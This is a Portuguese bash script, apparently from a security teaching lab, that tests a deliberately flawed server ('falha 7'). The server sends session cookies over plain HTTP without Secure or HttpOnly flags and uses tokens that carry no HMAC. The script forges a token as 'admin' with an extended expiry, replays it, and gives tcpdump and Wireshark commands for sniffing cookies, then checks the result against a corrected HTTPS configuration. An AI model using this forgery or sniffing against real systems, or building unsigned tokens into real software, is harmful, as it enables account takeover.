#!/usr/bin/env bash
# FALHA 7 — cookie sem Secure/HttpOnly servido por HTTP e token sem HMAC.
# Uso: ./f7-cookie-token.sh falha    (servidor subido com a config da falha, ver abaixo)
#      ./f7-cookie-token.sh correto  (servidor normal: HTTPS + HMAC)
#
# Subir a falha (em servidor/):
#   FALHA_COOKIE_INSEGURO=1 FALHA_TOKEN_SEM_HMAC=1 NGINX_CONF=../falhas/nginx-falha7.conf \
#     docker compose up -d --force-recreate
# Capturar o cookie em claro (outro terminal), uma das opções:
#   sudo tcpdump -i any -A -s0 'tcp port 80' | grep -i -E 'cookie|set-cookie'
#   Wireshark: filtro  http.cookie || http.set_cookie
# Correção (em servidor/):  docker compose up -d --force-recreate
source "$(dirname "$0")/comum.sh"
MODO="${1:?falha ou correto}"
U="f7usuario"; S="senha-sintetica-f7-123"
if [ "$MODO" = falha ]; then BASE="http://$DOMINIO"; CURL=(curl -s); else BASE="$URL"; CURL=(curl -s --cacert "$RAIZ"); fi

"${CURL[@]}" -o /dev/null "$BASE/cadastro" -d usuario=$U -d senha=$S || true

titulo "Login em $BASE — cabeçalho Set-Cookie"
CAB=$("${CURL[@]}" -D - -o /dev/null "$BASE/login" -d usuario=$U -d senha=$S | tr -d '\r')
echo "$CAB" | grep -i '^set-cookie' || { echo "(sem Set-Cookie; em modo 'correto' via HTTP o login é redirecionado)"; exit 1; }
TOK=$(echo "$CAB" | grep -io 'sessao=[^;]*' | cut -d= -f2)

titulo "Token original"
"${CURL[@]}" -b "sessao=$TOK" "$BASE/api/eu"; echo

titulo "Token alterado (usuário=admin, expiração +24 h)"
FORJ=$(python3 "$FALHAS_DIR/f7_token.py" "$TOK" | tee /dev/stderr | tail -1)
echo -n "Resposta do servidor: "
"${CURL[@]}" -w "  [HTTP %{http_code}]" -b "sessao=$FORJ" "$BASE/api/eu"; echo

if [ "$MODO" = falha ]; then
  titulo "Cookie legível por JavaScript (sem HttpOnly)"
  echo "No console do navegador em $BASE: document.cookie  → mostra sessao=..."
fi
